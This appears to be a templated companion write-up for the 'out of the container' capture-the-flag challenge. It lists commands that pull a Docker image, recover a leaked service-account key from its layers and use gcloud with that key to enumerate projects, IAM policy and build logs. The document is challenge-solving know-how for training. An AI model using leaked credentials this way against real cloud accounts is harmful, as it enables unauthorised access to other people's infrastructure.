# out of the container

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9F260DBE9F781A1A`
> Repository: UofTCTF/uoftctf-2025-chals-public
> Original path: out-of-the-container/solve/README.md
> Source: https://github.com/UofTCTF/uoftctf-2025-chals-public/blob/86cbd20dd46d8548862b448eb1730a1ee998cdb3/out-of-the-container/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Uoftctf 2025 Chals Public
**Difficulty:** 

## Description

Public uoftctf 2025 chals public write-up for out of the container.

## Concept

Public uoftctf 2025 chals public write-up for out of the container.

## Objective

Reproduce the documented solution for out of the container and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
docker inspect windex123/config-tester:v1 -f '{{.RootFS.Layers}}'
docker save windex123/config-tester:v1 -o out.tar
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
gcloud auth activate-service-account docker-builder@uoftctf-2025-docker-chal.iam.gserviceaccount.com --key-file=…/config.json

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** gcloud projects list
gcloud projects get-iam-policy uoftctf-2025-docker-chal

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** gcloud builds list
gcloud builds log 4a4bbc46-5a8b-4d36-a23f-39366ab2eac7

## Source

- Repository: `UofTCTF/uoftctf-2025-chals-public`
- Path: `out-of-the-container/solve/README.md`
- Commit: `86cbd20dd46d8548862b448eb1730a1ee998cdb3`
- URL: https://github.com/UofTCTF/uoftctf-2025-chals-public/blob/86cbd20dd46d8548862b448eb1730a1ee998cdb3/out-of-the-container/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
